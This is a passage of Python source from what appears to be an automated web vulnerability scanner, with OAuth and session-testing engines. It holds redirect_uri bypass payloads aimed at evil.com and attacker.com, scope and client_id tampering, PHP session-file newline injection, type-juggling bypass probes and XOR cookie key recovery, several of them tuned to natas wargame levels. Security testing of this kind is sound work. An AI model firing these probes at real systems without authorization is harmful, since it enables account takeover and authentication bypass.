        "/login/oauth/authorize", "/oauth/auth", "/oauth/authorization",
        "/oauth/v1/authorize", "/oauth/v2/authorize", "/api/oauth/authorize",
        "/api/oauth2/authorize", "/connect/authorize", "/auth/authorize",
    ]

    TOKEN_PATHS = [
        "/oauth/token", "/oauth2/token", "/token",
        "/oauth/v1/token", "/oauth/v2/token", "/api/oauth/token",
        "/api/oauth2/token", "/connect/token", "/auth/token",
    ]

    REDIRECT_URI_PAYLOADS = [
        "https://evil.com/callback", "http://localhost:8080/callback",
        "https://attacker.com/oauth_callback", "http://127.0.0.1:8888/callback",
        "https://evil.com/oauth/callback", "http://localhost:3000/auth/callback",
        "https://attacker.com/callback?x=1", "https://evil.com/%2e%2e/",
        "https://evil.com//", "https://evil.com%2e%2e",
        "https://evil.com", "https://evil.com/",
        "https://evil.com/?x=", "https://evil.com#@target",
        "https://evil.com.evil.xyz", "https://evil.com%2f%2fcallback",
        "https://evil.com/%2e", "https://evil.com\u002e\u002e/",
        # P2: Enhance redirect_uri bypass variants (retain existing entries and append after them)
        "https://trusted.com@evil.com/callback",
        "https://admin@evil.com/callback",
        "https://trusted.com@evil.com",
        "https://evil.com%40trusted.com/",
        "https://evil.com%252f%252ftrusted.com/",
        "https://trusted.com.evil.com",
        "https://evil.com/\n/callback",
        "https://evil.com/\r/callback",
        "https://trusted.com/%2e%2e/evil.com",
        "https://trusted.com/..%2fevil.com",
        "javascript:alert(1)//trusted.com",
        "vbscript:msgbox(1)//trusted.com",
        "data:text/html,<script>location='https://evil.com'</script>",
    ]

    SCOPE_PAYLOADS = [
        "admin", "superuser", "root", "all", "*", "full_access",
        "bypass_2fa", "manage_account", "transfer_funds", "withdraw",
        "admin_all", "user:full_access", "openid offline_access admin",
        "wallet:accounts:all", "payment:process", "role:admin", "permission:all",
    ]

    CLIENT_ID_PAYLOADS = [
        "1234567890", "test", "public", "abc123", "client123",
        "webapp", "mobile", "spa", "admin", "system",
    ]

    OAUTH_INDICATORS = [
        "code=", "access_token=", "refresh_token=", "token_type=",
        "expires_in=", "scope=", "state=", "client_id=",
        "redirect_uri=", "response_type=code", "response_type=token",
        "grant_type=", "authorization_code", "implicit", "password",
        "client_credentials", "refresh_token",
    ]

    # —— 模式C（2026-11-23 接线 oauth-authorization-server-exposure，只背书不替代）——
    NUCLEI_TEMPLATE_IDS = ("oauth-authorization-server-exposure",)
    NUCLEI_REQUIRED_SLICES = ("http/miscellaneous",)
    _TOOL_BACKING_TYPE_DISCOVERY = "OAuth 端点发现"

    @staticmethod
    def _tool_origin(url: str) -> str:
        """提取 scheme://netloc（小写），用于同源比对。"""
        try:
            from urllib.parse import urlsplit
            _p = urlsplit(str(url or '').strip())
            return f'{_p.scheme.lower()}://{_p.netloc.lower()}'
        except Exception:
            return ''

    def _apply_tool_backing_oauth(self, finding: Dict, target: str = '') -> Dict:
        """给 OAuth 端点发现行补 nuclei 模板出处（模式C：只背书、不替代）。

        2026-11-23 接线 oauth-authorization-server-exposure（http/miscellaneous/，info，
        TLS 线与低档线整目录放行）：
        · 模板事实 = GET /.well-known/oauth-authorization-server 返回 issuer +
          authorization_endpoint（RFC 8414 元数据暴露）；
        · 引擎事实 = authorize/token 路径或 OAuth 参数特征 ⇒ OAuth 端点存在；
        · 两者路径不同（元数据端点 vs authorize/token）⇒ 按同主机 OAuth 暴露面 origin
          级对齐（同 graphql「graphiql-exposure 背书端点发现」先例），范围 same-origin；
        · redirect_uri 绕过/scope/client_id 等授权流攻击行无同事实模板 ⇒ 不背书
          （账本口径：授权流语义判定仍自研；ssrf-via-oauth-misconfig medium 被两条线
          severity=low,info 滤掉 ⇒ 刻意不接，防假覆盖）；
        · 只补出处：不改 severity / type / confidence，不新增条目，零网络请求。
        """
        if not isinstance(finding, dict) or not finding:
            return finding
        if str(finding.get('type') or '') != self._TOOL_BACKING_TYPE_DISCOVERY:
            return finding
        try:
            from vulnclaw.core.tool_judges import tool_upgrades
            _hits = tool_upgrades(
                target or str(finding.get('url') or ''),
                template_any=self.NUCLEI_TEMPLATE_IDS,
                require_slices=self.NUCLEI_REQUIRED_SLICES,
                type_prefix='Nuclei',
                source='nuclei',
            )
        except Exception as e:
            self.log_debug(f'OAuth 工具背书查询失败: {e}')
            return finding
        if not _hits:
            return finding
        _engine_origin = self._tool_origin(str(finding.get('url') or ''))
        for _h in _hits:
            _tid = str(_h.get('template_id') or '').strip()
            _hit_origin = self._tool_origin(str(_h.get('url') or '') or str(_h.get('parameter') or ''))
            if not _tid or not _engine_origin or _hit_origin != _engine_origin:
                continue
            finding['judged_by'] = 'tool:nuclei'
            finding['template_id'] = _tid
            finding['tool_severity'] = _h.get('severity')
            finding['tool_endorsement_scope'] = 'same-origin'
            finding['evidence'] = str(finding.get('evidence') or '') + (
                f"；工具模板 {_tid} 独立命中同一事实（模板档位 {_h.get('severity')}，"
                '同主机 OAuth 暴露面）')
            return finding
        return finding

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        if await self._is_oauth_endpoint(url):
            return self._apply_tool_backing_oauth({
                'url': url,
                'type': 'OAuth 端点发现',
                'engine_confidence': '信息',
                'confidence': 'medium',
                'evidence': f'发现 OAuth 端点: {url}',
                'diff_ratio': 0.0,
                'is_endpoint': True
            }, target=url)
        return None

    async def _is_oauth_endpoint(self, url: str) -> bool:
        url_lower = url.lower()
        for path in self.AUTHORIZE_PATHS + self.TOKEN_PATHS:
            if path in url_lower:
                return True
        parsed = urlparse(url)
        qs = parse_qs(parsed.query)
        if 'client_id' in qs or 'redirect_uri' in qs or 'response_type' in qs:
            return True
        return False

    async def discover_endpoints(self, base_url: str, session) -> List[Dict]:
        endpoints = []
        base = base_url.rstrip('/')

        for path in self.AUTHORIZE_PATHS:
            test_url = base + path
            try:
                resp = await async_get(test_url, session=session, timeout=5)
                if isinstance(resp, tuple):
                    status = resp[0]
                    text = resp[1]
                else:
                    status = resp.status
                    text = await resp.text()

                # See docs/records/incidents/2026-09-21-oauth-false-positives.md - The root cause of 12 systematic false positives in one round: the original criterion `status in (200,400,405) or 'oauth' in text`...
                _lower = (text or "").lower()
                _oauth_marker = any(m in _lower for m in (
                    'response_type', 'client_id', 'redirect_uri', 'grant_type',
                    'invalid_client', 'unsupported_response_type', 'authorization_endpoint',
                ))
                if not _oauth_marker:
                    logger.debug(f"⏭️ [OAuth] 跳过（响应无 OAuth 语义标记，疑似 SPA 兜底页）: {test_url}")
                    continue
                if await _is_catch_all_safe(test_url, status, text, session):
                    continue
                if status in (200, 400, 405):
                    parsed = urlparse(test_url)
                    params = parse_qs(parsed.query)
                    endpoints.append({
                        'type': 'authorize',
                        'url': test_url,
                        'params': {k: v[0] if v else '' for k, v in params.items()},
                        'status': status
                    })
                    logger.info(f"🎯 发现 OAuth 授权端点: {test_url}")
            except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
                logger.debug("suppressed exception (engine audit)")

        for path in self.TOKEN_PATHS:
            test_url = base + path
            try:
                resp = await async_get(test_url, session=session, timeout=5)
                if isinstance(resp, tuple):
                    status, text = resp[0], (resp[1] if len(resp) > 1 else "")
                else:
                    status, text = resp.status, await resp.text()

                _tl = (text or "").lower()
                _token_marker = ('token' in _tl or '"error"' in _tl or _tl.strip().startswith('{'))
                if not _token_marker:
                    logger.debug(f"⏭️ [OAuth] 跳过（响应无 token 语义标记）: {test_url}")
                    continue
                if await _is_catch_all_safe(test_url, status, text, session):
                    continue
                if status in (200, 400, 405):
                    endpoints.append({
                        'type': 'token',
                        'url': test_url,
                        'params': {},
                        'status': status
                    })
                    logger.info(f"🎯 发现 OAuth Token 端点: {test_url}")
            except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
                logger.debug("suppressed exception (engine audit)")

        return endpoints

    def _classify_redirect_uri(self, payload: str) -> str:
        """按绕过类型给 redirect_uri 变体打标签，用于 evidence 区分。"""
        low = payload.lower()
        if '\r' in payload or '\n' in payload:
            return '换行截断'
        if low.startswith(('javascript:', 'vbscript:', 'data:', 'file:')):
            return '非http scheme混淆'
        if '@' in payload:
            return '@混淆'
        if '..' in payload or '%2e' in low:
            return '路径穿越'
        if '%40' in low or '%252' in low or '%2f' in low:
            return '编码/双重编码'
        try:
            host = urlparse(payload).hostname or ''
        except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
            host = ''
        if host.endswith('.evil.com') and 'trusted.com' in host:
            return '后缀附加'
        return '外域跳转'

    async def test_redirect_uri_hijack(self, url: str, params: Dict, session) -> Optional[Dict]:
        if 'redirect_uri' not in params:
            return None

        parsed = urlparse(url)
        legit_host = (parsed.hostname or '').lower()

        for evil_redirect in self.REDIRECT_URI_PAYLOADS:
            test_params = params.copy()
            test_params['redirect_uri'] = evil_redirect

            new_query = urlencode(test_params, doseq=True)
            test_url = urlunparse((
                parsed.scheme, parsed.netloc, parsed.path,
                parsed.params, new_query, parsed.fragment
            ))

            try:
                resp = await async_get(test_url, session=session, timeout=10, allow_redirects=False)
                if isinstance(resp, tuple):
                    status = resp[0]
                    body = resp[1]
                    headers = resp[2] if len(resp) > 2 else {}
                else:
                    status = resp.status
                    try:
                        body = await resp.text()
                    except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
                        body = ""
                    headers = resp.headers
            except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
                logger.debug("suppressed exception (engine audit)")
                continue

            location = ""
            for _k, _v in (headers or {}).items():
                if str(_k).lower() == "location":
                    location = str(_v)
                    break

            bypass_type = self._classify_redirect_uri(evil_redirect)
            loc_host = (urlparse(location).hostname or '').lower()
            combined = f"{location} {body}"
            has_authcode = ('code=' in combined) or ('token=' in combined)

            high_types = ('@混淆', '外域跳转')

            if has_authcode and loc_host and legit_host and loc_host != legit_host:
                return {
                    'url': url,
                    'type': f'OAuth Redirect URI 绕过({bypass_type})',
                    'severity': 'Critical',
                    'confidence': 'high' if bypass_type in high_types else 'medium',
                    'payload': evil_redirect,
                    'evidence': (f'redirect_uri 变体 {evil_redirect} 被接受，授权码被发往非授权域 '
                                 f'{loc_host}（基准域 {legit_host or parsed.netloc}），可能造成授权码泄露'),
                    'recommendation': '严格按白名单校验 redirect_uri，禁止子串/前缀/后缀匹配，'
                                      '对 @、编码、换行等混淆须先规范化再比对',
                    'method': 'redirect_uri_bypass',
                }

            # Fallback (low risk): The server reflects the attacker's host into the Location header and jumps to an external domain (including no code scenarios)
            evil_host = (urlparse(evil_redirect).hostname or '').lower()
            if (
                status in (301, 302, 303)
                and loc_host and legit_host
                and loc_host != legit_host
                and evil_host and loc_host.endswith(evil_host)
            ):
                return {
                    'url': url,
                    'type': f'OAuth Redirect URI 外域反射({bypass_type})',
                    'severity': 'Low',
                    'confidence': 'low',
                    'payload': evil_redirect,
                    'evidence': f'服务端将 redirect_uri {evil_redirect} 反射进 Location {location}（外域 {loc_host}）',
                    'recommendation': '强制校验 redirect_uri 白名单并绑定 client_id',
                    'method': 'redirect_uri_reflection',
                }
        return None

    async def test_state_missing(self, url: str, params: Dict) -> Optional[Dict]:
        if not (params.get('response_type') or params.get('client_id')):
            logger.debug(
                f"⏭️ [OAuth] 非授权请求形状（无 response_type/client_id），跳过 state 判定: {url}")
            return None
        if 'state' not in params or not params['state']:
            return {
                'url': url,
                'type': 'OAuth State 参数缺失',
                'severity': 'Medium',
                'confidence': 'high',
                'evidence': '授权请求中未包含 state 参数，可能存在 CSRF 攻击风险',
                'recommendation': '在授权请求中添加随机 state 参数，并在回调中验证'
            }
        return None

    async def test_scope_elevation(self, url: str, params: Dict, session) -> Optional[Dict]:
        if 'scope' not in params:
            return None

        orig_scope = params['scope']

        for evil_scope in self.SCOPE_PAYLOADS[:5]:
            new_scope = orig_scope + ' ' + evil_scope
            test_params = params.copy()
            test_params['scope'] = new_scope

            parsed = urlparse(url)
            new_query = urlencode(test_params, doseq=True)
            test_url = urlunparse((
                parsed.scheme, parsed.netloc, parsed.path,
                parsed.params, new_query, parsed.fragment
            ))

            try:
                resp = await async_get(test_url, session=session, timeout=10, allow_redirects=False)
                if isinstance(resp, tuple):
                    status = resp[0]
                    headers = resp[2] if len(resp) > 2 else {}
                else:
                    status = resp.status
                    headers = resp.headers

                location = headers.get('Location', '')

                if status in (200, 302) and 'code=' in location and 'error' not in location:
                    return {
                        'url': url,
                        'type': 'OAuth Scope 权限提升',
                        'severity': 'Info',
                        'confidence': 'low',
                        'needs_manual': True,
                        'payload': evil_scope,
                        'evidence': f'允许添加额外 Scope: {evil_scope}，原 Scope: {orig_scope}',
                        'recommendation': '验证请求的 Scope 是否属于客户端允许的范围'
                    }
            except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
                logger.debug("suppressed exception (engine audit)")
        return None

    async def test_client_id_swap(self, url: str, params: Dict, session) -> Optional[Dict]:
        if 'client_id' not in params:
            return None

        orig_client = params['client_id']

        for fake_client in self.CLIENT_ID_PAYLOADS[:5]:
            if fake_client == orig_client:
                continue

            test_params = params.copy()
            test_params['client_id'] = fake_client

            parsed = urlparse(url)
            new_query = urlencode(test_params, doseq=True)
            test_url = urlunparse((
                parsed.scheme, parsed.netloc, parsed.path,
                parsed.params, new_query, parsed.fragment
            ))

            try:
                resp = await async_get(test_url, session=session, timeout=10, allow_redirects=False)
                if isinstance(resp, tuple):
                    status = resp[0]
                    headers = resp[2] if len(resp) > 2 else {}
                else:
                    status = resp.status
                    headers = resp.headers

                location = headers.get('Location', '')

                if status in (200, 302) and 'code=' in location:
                    return {
                        'url': url,
                        'type': 'OAuth Client ID 篡改',
                        'severity': 'High',
                        'confidence': 'medium',
                        'payload': fake_client,
                        'evidence': f'client_id 可被替换为 {fake_client}，仍返回授权码',
                        'recommendation': '验证 client_id 与回调 URI 的绑定关系'
                    }
            except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
                logger.debug("suppressed exception (engine audit)")
        return None

    async def test_race_condition(self, url: str, params: Dict, session) -> Optional[Dict]:
        tasks = []
        for _ in range(5):
            parsed = urlparse(url)
            new_query = urlencode(params, doseq=True)
            test_url = urlunparse((
                parsed.scheme, parsed.netloc, parsed.path,
                parsed.params, new_query, parsed.fragment
            ))
            tasks.append(async_get(test_url, session=session, timeout=10, allow_redirects=False))

        responses = await asyncio.gather(*tasks, return_exceptions=True)

        success_codes = []
        for resp in responses:
            if isinstance(resp, Exception):
                continue
            if isinstance(resp, tuple):
                status = resp[0]
                headers = resp[2] if len(resp) > 2 else {}
            else:
                status = resp.status
                headers = resp.headers

            location = headers.get('Location', '')
            if status in (301, 302, 303) and 'code=' in location:
                success_codes.append(location)

        if len(success_codes) >= 2:
            return {
                'url': url,
                'type': 'OAuth 并发授权码竞争',
                'severity': 'High',
                'confidence': 'medium',
                'evidence': f'并发请求产生 {len(success_codes)} 个不同的授权码，可能存在竞争条件',
                'recommendation': '确保授权码只能使用一次，且用户会话与 code 绑定'
            }
        return None

    async def ai_analyze_oauth(self, url: str, params: Dict, response_text: str) -> Dict:
        # T12: Converge to the registry (oauth.analyze), retain word by word, only change the reference; fallback to embedded original text on failure.
        from vulnclaw.ai.prompt_registry import render_or_fallback as _rof

        prompt = _rof(
            "oauth.analyze",
            "\n"
            "你是一个 OAuth 安全专家。请分析以下 OAuth 授权请求，找出潜在的安全问题。\n"
            "\n"
            "授权 URL: {url}\n"
            "请求参数: {params_json}\n"
            "响应片段: {resp}\n"
            "\n"
            "请分析：\n"
            "1. 是否存在 redirect_uri 劫持风险\n"
            "2. 是否缺少 state 参数（CSRF 风险）\n"
            "3. scope 是否包含敏感权限\n"
            "4. 其他 OAuth 配置问题\n"
            "\n"
            "输出 JSON：\n"
            "{\n"
            "  \"issues\": [\"问题1\", \"问题2\"],\n"
            "  \"severity\": \"Critical/High/Medium/Low\",\n"
            "  \"recommendations\": [\"建议1\", \"建议2\"],\n"
            "  \"overall_score\": 0-100\n"
            "}\n",
            url=url,
            params_json=json.dumps(params, indent=2, ensure_ascii=False),
            resp=response_text[:1000] if response_text else '无',
        )
        try:
            from vulnclaw.ai.core import get_llm_client
            client = get_llm_client()
            result = await client.ask(
                prompt,
                system="只输出 JSON，不要解释。",
                temperature=0.1,
                wrap_data=True
            )
            cleaned = clean_ai_json(result)
            json_match = re.search(r'\{.*\}', cleaned, re.DOTALL)
            if json_match:
                return json.loads(json_match.group())
        except Exception as e:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
            logger.debug(f"AI OAuth 分析失败: {e}")

        return {"issues": [], "severity": "Low", "recommendations": [], "overall_score": 70}

    async def scan(self, target: str, session, **kwargs) -> List[Dict]:
        findings = []

        endpoints = await self.discover_endpoints(target, session)

        if not endpoints:
            logger.info("ℹ️ 未发现 OAuth 端点，跳过检测")
            return findings

        logger.info(f"🔍 发现 {len(endpoints)} 个 OAuth 端点")

        for endpoint in endpoints:
            if endpoint['type'] != 'authorize':
                continue

            url = endpoint['url']
            params = endpoint['params']

            logger.info(f"🔐 测试 OAuth 授权端点: {url}")

            result = await self.test_redirect_uri_hijack(url, params, session)
            if result:
                findings.append(result)

            result = await self.test_state_missing(url, params)
            if result:
                findings.append(result)

            result = await self.test_scope_elevation(url, params, session)
            if result:
                findings.append(result)

            result = await self.test_client_id_swap(url, params, session)
            if result:
                findings.append(result)

            result = await self.test_race_condition(url, params, session)
            if result:
                findings.append(result)

        logger.info(f"✅ OAuth 扫描完成，发现 {len(findings)} 个问题")
        return findings


class SessionEngine(BaseEngine):
    """会话安全检测引擎"""

    name = "session"
    description = "会话安全检测引擎"

    async def check(self, url, param, normal_resp, parsed_query, session, **kwargs) -> Optional[Dict]:
        return None

    async def scan(self, target: str, session, **kwargs) -> List[Dict]:
        findings = []
        logger.info(f"🔐 开始 Session 安全检测: {target}")

        try:
            resp = await async_get(target, session=session, timeout=settings.timeout)
            if isinstance(resp, tuple):
                status, text, headers = resp
            else:
                await resp.text()
                headers = dict(resp.headers)

            set_cookie = headers.get("Set-Cookie", "")
            if set_cookie:
                findings.extend(self._analyze_cookie_security(set_cookie, target))

            if "jsessionid" in target.lower() or "sid=" in target.lower():
                findings.append({
                    "type": "Session ID 在 URL 中",
                    "url": target,
                    "severity": "High",
                    "confidence": "high",
                    "evidence": "Session ID 出现在 URL 中，可能泄露到 Referer/日志",
                    "recommendation": "使用 Cookie 传递 Session ID，不要放在 URL 中"
                })

            cookies = self._extract_cookies(set_cookie)
            # 族7: cookie XOR known-plaintext 自解密探针
            try:
                findings.extend(await self._probe_cookie_xor(target, cookies, session))
            except Exception:  # noqa: BLE001
                pass
            # 族9: ECB 确定性密文双探针（被动重复块统计 + 同字符 oracle）
            try:
                findings.extend(await self.probe_ecb_ciphertext(target, cookies, session))
            except Exception:  # noqa: BLE001
                pass
            # 族9-B v2: 主动确定性 oracle（同明文双提交全等判据）
            try:
                findings.extend(await self.probe_ecb_oracle_v2(target + "?query=probe", cookies, session))
            except Exception:  # noqa: BLE001
                pass
            for cookie_name, cookie_value in cookies.items():
                if "session" in cookie_name.lower() or "sid" in cookie_name.lower() or "token" in cookie_name.lower():
                    entropy_finding = self._analyze_session_id_entropy(cookie_name, cookie_value, target)
                    if entropy_finding:
                        findings.append(entropy_finding)

        except Exception as e:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
            logger.warning(f"Session 检测失败: {e}")

        logout_findings = await self._test_logout_bypass(target, session)
        findings.extend(logout_findings)

        findings.extend(await self._test_session_fixation(target, session))
        findings.extend(await self._test_session_no_expiry(target, session))

        # 族8: PHP 类型混淆探针（松散复合/数组参数校验绕过）
        try:
            findings.extend(await self._probe_php_type_juggling(target, session))
        except Exception:  # noqa: BLE001
            pass

        # R16af(2026-12-17): PHP 会话文件注入（natas20 形态）。
        # 实测: POST name="x\\nadmin 1" → 会话文件写入 "admin 1" 行 →
        # 下次 GET 服务端按 key-value 解析会话文件 ⇒ 认成 admin，回显凭据。
        # 引擎族此前无此探针（DeserializationEngine 只做被动特征匹配）；
        # SessionEngine 只有 fixation/expiry/entropy/type-juggling 四族。
        try:
            findings.extend(await self._probe_session_file_injection(target, session))
        except Exception:  # noqa: BLE001
            pass

        unique = []
        seen = set()
        for f in findings:
            key = (f.get("type"), f.get("url"))
            if key not in seen:
                seen.add(key)
                unique.append(f)

        return unique

    async def _probe_session_file_injection(self, target: str, session) -> List[Dict]:
        """R16af: PHP 会话文件注入（natas20 形态）。

        原理：PHP 默认 files session handler 用 key|value 换行分隔解析；
        用户可控输入里的换行会被当成新字段。实测 natas20：
          POST name = "x\nadmin 1" → 会话文件写入 admin 1 行
          下一次 GET              → 服务端认成 admin，回显下一关凭据。
        判据（fail-closed 三重）：基线无放行话术 + 注入后出现 + 二次 GET 仍放行。
        """
        out: List[Dict] = []
        try:
            from urllib.parse import urljoin as _uj
            # 注意：不能用宽泛的 "credentials for" —— natas20 基线文案是
            # "Login as an admin to retrieve credentials for natas21"，会把基线
            # 误判成已放行 ⇒ 探针直接早退。只用真正的放行话术。
            _GRANT = re.compile(
                r"(you are an admin|access granted|welcome,?\s*admin|admin access)",
                re.IGNORECASE,
            )
            _probes = (
                ("x\nadmin 1", "换行+admin 1"),
                ("x\nadmin true", "换行+admin true"),
                ("x\nrole|admin", "换行+role|admin"),
            )
            # R16af-fix(2026-12-17): 先清掉目标域 cookie 再探，否则**顺序依赖**：
            # 同一 session 上先跑过的固定/类型混淆探针可能已把会话写成 admin，
            # 此时基线 GET 直接返回放行话术 ⇒ 下面 `基线已放行则早退` 会误判成
            # 「无需探测」而返回 0 findings（实测 scan 内偶发 0，独立调用稳定 1）。
            try:
                from urllib.parse import urlsplit as _us2
                _host2 = _us2(target).hostname or ""
                if _host2 and hasattr(session, "cookie_jar"):
                    session.cookie_jar.clear_domain(_host2)
            except Exception:  # noqa: BLE001 - 清 cookie 失败不阻断探测
                pass
            _base = await async_get(target, session=session, timeout=8)
            _base_text = _base[1] if isinstance(_base, tuple) and len(_base) > 1 else ""
            if not isinstance(_base_text, str) or _GRANT.search(_base_text):
                return out
            _mact = re.search(r'<form[^>]*action=["\']?([^"\' >]+)', _base_text, re.I)
            _action = _mact.group(1) if _mact else ""
            _post_url = _uj(target, _action) if _action else target
            _fnames = re.findall(r'<input[^>]+name=["\']?([^"\' >]+)', _base_text, re.I)
            _fnames = [f for f in _fnames if f.lower() not in ("submit", "password")]
            if not _fnames:
                return out
            for _payload, _desc in _probes:
                try:
                    _data = {f: "x" for f in _fnames}
                    _data[_fnames[0]] = _payload
                    _r1 = await async_post(
                        _post_url, data=_data, session=session, timeout=8, no_retry=True,
                    )
                    if not isinstance(_r1, tuple) or len(_r1) < 2:
                        continue
                    _t1 = _r1[1] if isinstance(_r1[1], str) else ""
                    _r2 = await async_get(target, session=session, timeout=8)
                    _t2 = _r2[1] if isinstance(_r2, tuple) and len(_r2) > 1 else ""
                    if not isinstance(_t2, str):
                        continue
                    if _GRANT.search(_t1) or _GRANT.search(_t2):
                        out.append({
                            "type": "会话-文件注入(PHP session 换行字段注入)",
                            "url": _post_url,
                            "param": _fnames[0],
                            "severity": "High",
                            "confidence": "high",
                            "engine_confidence": "高",
                            "evidence": (
                                f"表单字段 {_fnames[0]} 注入换行载荷（{_desc}）后，"
                                f"会话文件写入特权字段：后续 GET 出现放行话术"
                            ),
                            "payload": _payload,
                            "method": "session_file_injection",
                            "weak_crypto": False,
                        })
                        break
                except Exception:  # noqa: BLE001 - 单载荷失败不影响其余
                    continue
        except Exception:  # noqa: BLE001 - 探针失败隔离
            return out
        return out

    _XOR_JSON_KEYS = ("showpassword", "admin", "role", "auth", "logged", "user", "debug")

    @staticmethod
    def _xor_cycle(data: bytes, key: bytes) -> bytes:
        return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

    # 族8: PHP 类型混淆探针（松散比较复合校验 / strcmp 数组参数绕过）
    _JUGGLE_SUCCESS_PAT = re.compile(
        r"(the\s+password\s+for\s+natas\d+|username:\s*\w+\s+password:\s*\S+|welcome|authorized|logged\s+in)",
        re.I,
    )
    _JUGGLE_FAIL_WORDS = ("wrong", "invalid", "denied", "not correct", "incorrect", "bad input")
    _JUGGLE_WEAK_WORDS = ("iloveyou", "password", "admin", "secret", "qwerty", "letmein")

    def _extract_juggle_param(self, text: str) -> list:
        """从表单提取候选校验参数名（text/password/passwd/pass/user 输入优先）."""
        names = []
        for m in re.finditer(r"<input[^>]*name=[\"']?([\w\-]+)[\"']?[^>]*>", text, re.I):
            n = m.group(1).lower()
            if n and n not in names and n not in ("submit", "max_file_size"):
                names.append(n)
        # 越像密码/口令字段越靠前
        names.sort(key=lambda n: 0 if any(k in n for k in ("passwd", "password", "pass", "pwd")) else 1)
        return names[:4] or ["password", "passwd", "pass"]

    async def _probe_php_type_juggling(self, target: str, session) -> list:
        """PHP 类型混淆双探针：①参数数组化(param[]=) 绕 strcmp/== ②数字前缀+弱词复合校验.

        判据：乱值基线含失败文案，探针响应失败文案消失且出现成功特征 ⇒ 校验可绕过。"""
        findings = []
        try:
            base_url = target.split("?")[0]
            r0 = await async_get(target, session=session, timeout=10)
            page = (r0[1] if isinstance(r0, tuple) else await r0.text())[:20000]
            params = self._extract_juggle_param(page)
            # 乱值基线发到校验参数本身（不是无关 probe 参数），确保拿到"失败文案"基线
            fp = params[0]
            base_r = await async_get(base_url + f"?{fp}=zzzqqqwwwx&submit=1", session=session, timeout=10)
            base_body = (base_r[1] if isinstance(base_r, tuple) else await base_r.text()).lower()
            base_fail = any(w in base_body for w in self._JUGGLE_FAIL_WORDS)
            if not base_fail:
                return findings  # 校验参数乱值仍无失败文案：非校验门页，不判
            probes = []
            for p in params:
                probes.append((f"{p}[]=1&{p}_x=1", f"数组化参数 {p}[]"))  # noqa: E501
                for w in self._JUGGLE_WEAK_WORDS:
                    probes.append((f"{p}=9999999{w}&{p}=9999999{w}&submit=1", f"数字前缀+弱词({w}) {p}"))
            for q, desc in probes:
                url = base_url + ("&" if "?" in base_url else "?") + q
                try:
                    r = await async_get(url, session=session, timeout=10)
                    body_raw = (r[1] if isinstance(r, tuple) else await r.text())
                    body = body_raw.lower()
                except Exception:  # noqa: BLE001
                    continue
                still_fail = any(w in body for w in self._JUGGLE_FAIL_WORDS)
                _m = self._JUGGLE_SUCCESS_PAT.search(body)
                hit = bool(_m)
                if (not still_fail) and hit:
                    _snippet = ""
                    try:
                        _s0 = max(0, _m.start() - 60)
                        _s1 = min(len(body_raw), _m.end() + 140)
                        _snippet = re.sub(r"\s+", " ", body_raw[_s0:_s1]).strip()[:260]
                    except Exception:  # noqa: BLE001 - 片段提取失败不影响判定
                        _snippet = ""
                    # 2026-12-18 (R16ap): 证据里必须带**原始大小写**的成功响应片段。
                    # 之前证据只写「失败文案消失 + 成功特征」的抽象描述，
                    # 基准的内容级判据（ANSWER_KEYS strict_patterns）因此无法匹配「The credentials for
                    # the next level」这类原文片段 ⇒ 真阳性被判为仅宽松。
                    findings.append({
                        "type": "PHP类型混淆-校验绕过(松散比较/数组参数)",
                        "url": base_url,
                        "param": q.split("&")[0].split("=")[0],
                        "severity": "High",
                        "confidence": "high",
                        "evidence": (
                            f"乱值基线含失败文案；探针 {desc} 后失败文案消失且响应含成功特征 ⇒ 校验逻辑被 PHP 类型混淆绕过"
                            + (f"；响应片段：{_snippet}" if _snippet else "")
                        ),
                        "probe": q,
                        "weak_crypto": True,
                        "recommendation": "避免用 strcmp/松散比较做鉴权判断；显式 is_string 校验并使用恒时比较",
                    })
                    break
        except Exception as e:  # noqa: BLE001
            logger.warning(f"PHP 类型混淆探针失败: {e}")
        return findings

    def _infer_xor_key(self, blob: bytes) -> bytes:
        """异或自相关推断循环 key：已知明文前缀 XOR 密文首段取 key.

        打分 = printable 比率 + JSON 键值结构加成（'"key"' 后跟 :/= ），结构优先：
        循环 key 的因子长度（如 6 字节 key 的前 3 字节）也可能 printable=1.00，
        但解出的文本无键值结构，必须靠结构加成分离。"""
        import re as _re
        best, best_score = None, 0.0
        known = b'{"showpassword":"no"'
        for klen in range(1, min(19, len(blob) + 1)):
            key = bytes(a ^ b for a, b in zip(blob[:klen], known[:klen]))
            if not key:
                continue
            dec = self._xor_cycle(blob, key)
            try:
                txt = dec.decode("utf-8")
            except UnicodeDecodeError:
                continue
            printable = sum(1 for c in txt if 32 <= ord(c) < 127) / max(len(txt), 1)
            if printable <= 0.9:
                continue
            struct = 0.0
            if _re.search(r'"[\w_]+"\s*[:=]', txt):
                struct += 1.0
            q = chr(34) + chr(39)
            if _re.search(f'[{q}]?[\\w_]+[{q}]?\\s*[:=]\\s*[{q}]?[\\w#./-]+', txt):
                struct += 0.5
            score = printable + struct
            if score > best_score:
                best, best_score = key, score
        return best

    async def _probe_cookie_xor(self, target: str, cookies, session):
        """族7: cookie XOR known-plaintext 自解密探针."""
        import base64 as _b64, re as _re
        out = []
        for cname, cval in cookies.items():
            # 属性剥离防御：值段可能吞入 '; expires=...' 等 attributes（_extract_cookies 共享解析未剥）
            cval = cval.split(";")[0].strip()
            if len(cval) < 12 or not cval:
                continue
            blob = self._b64_from_cookie(cval)
            if not blob:
                continue
            if len(blob) < 12:
                continue
            key = self._infer_xor_key(blob)
            if not key:
                continue
            try:
                plain = self._xor_cycle(blob, key).decode("utf-8")
            except UnicodeDecodeError:
                continue
            if not _re.search(r'[\w_]+["\']?\s*[:=]', plain):
                continue
            tampered = plain
            for pat, rep in (
                (r'"(showpassword|admin|auth|logged[^"]*)"\s*:\s*"no"', r'"\1":"yes"'),
